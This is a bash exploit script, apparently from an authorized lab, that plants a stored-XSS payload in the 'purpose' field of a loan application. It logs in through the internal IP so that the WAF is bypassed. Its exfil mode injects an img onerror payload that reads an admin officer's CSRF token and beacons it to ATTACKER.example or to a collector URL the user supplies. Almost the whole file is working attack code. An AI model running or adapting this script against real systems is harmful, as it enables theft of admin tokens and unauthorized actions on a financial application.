#!/usr/bin/env bash
# FlexiCred s15 — authorized lab. Task 5 Stored-XSS via the customer loan app,
# submitted to the INTERNAL app origin (10.0.0.20) so the edge nginx WAF is
# NOT in the path. Payload goes in `purpose`; it renders in the admin officer
# review console via dangerouslySetInnerHTML (raw innerHTML) -> <img onerror> fires.
#
# Usage:
#   ./xss.sh                          # store the clean alert(document.domain) proof
#   ./xss.sh https://your.collector/x # store the impactful CSRF-token exfil payload
#   ./xss.sh --benign                 # sanity check (harmless purpose)
#
# Prereq: you reach the loan app internally. This script pins the host to the
# internal IP with --resolve, so it works whether or not the hosts file is set.
set -euo pipefail

IP="10.0.0.20"                 # loan app internal IP (NOT 172.16.20.31 = DB/admin box)
H="s15.loan.flexicred.world"
USER="sarthi.darji8"
PASS="REDACTED_PASSWORD"
SCHEME="https"                    # if 443 doesn't answer internally, set SCHEME=http
ATTACKER="https://ATTACKER.example/x"

MODE="alert"
if [ "${1:-}" = "--benign" ]; then
  MODE="benign"
elif [ -n "${1:-}" ]; then
  MODE="exfil"; ATTACKER="$1"
fi

R=(--resolve "$H:443:$IP")
[ "$SCHEME" = "http" ] && R=(--resolve "$H:80:$IP")
BASE="$SCHEME://$H"

# --- Step 1: login, capture session cookie + CSRF token ---
CSRF=$(curl -sk "${R[@]}" -c jar.txt \
  -H 'content-type: application/json' \
  -d "{\"username\":\"$USER\",\"password\":\"$PASS\",\"admin\":false}" \
  "$BASE/api/auth/login" | python3 -c 'import sys,json;print(json.load(sys.stdin)["csrfToken"])')
echo "csrf=$CSRF"

# --- Step 2: build JSON body (payload in `purpose`) ---
python3 - "$MODE" "$ATTACKER" > body.json <<'PY'
import json, sys
mode, attacker = sys.argv[1], sys.argv[2]
if mode == "benign":
    purpose = "BENIGN-sanity-check"
elif mode == "alert":
    # clean proof: fires in the officer DOM, prints the admin origin
    purpose = '<img src=x onerror="alert(document.domain)">'
else:
    # impactful: read officer CSRF token from /api/auth/me and beacon it out
    purpose = ('<img src=x onerror="'
               "fetch('/api/auth/me').then(r=>r.json())"
               ".then(d=>new Image().src='" + attacker + "?t='+encodeURIComponent(d.csrfToken))"
               '">')
print(json.dumps({
    "type": "Personal", "amount": 50000, "tenureMonths": 12,
    "repaymentFrequency": "Monthly", "repaymentMethod": "Net Banking", "repaymentAccount": "demo",
    "purpose": purpose,
    "confirmAccuracy": True, "acceptTerms": True, "consentProcessing": True, "noGuarantee": True
}))
PY
echo "mode=$MODE  purpose=$(python3 -c 'import json;print(json.load(open("body.json"))["purpose"])')"

# --- Step 3: submit the loan application (expect HTTP 200 internally; no WAF) ---
echo "--- submit ---"
curl -sk "${R[@]}" -b jar.txt \
  -H 'content-type: application/json' \
  -H "x-csrf-token: $CSRF" \
  --data-binary @body.json \
  "$BASE/api/applications" -w "\nHTTP %{http_code}\n"

# --- Step 4: verify it stored verbatim (markup intact == stored, unsanitized) ---
echo "--- verify (my applications) ---"
curl -sk "${R[@]}" -b jar.txt "$BASE/api/applications" \
  | python3 -c 'import sys,json
for a in json.load(sys.stdin):
    print(a.get("reference"), "=>", repr(a.get("purpose")))' 2>/dev/null | tail -5
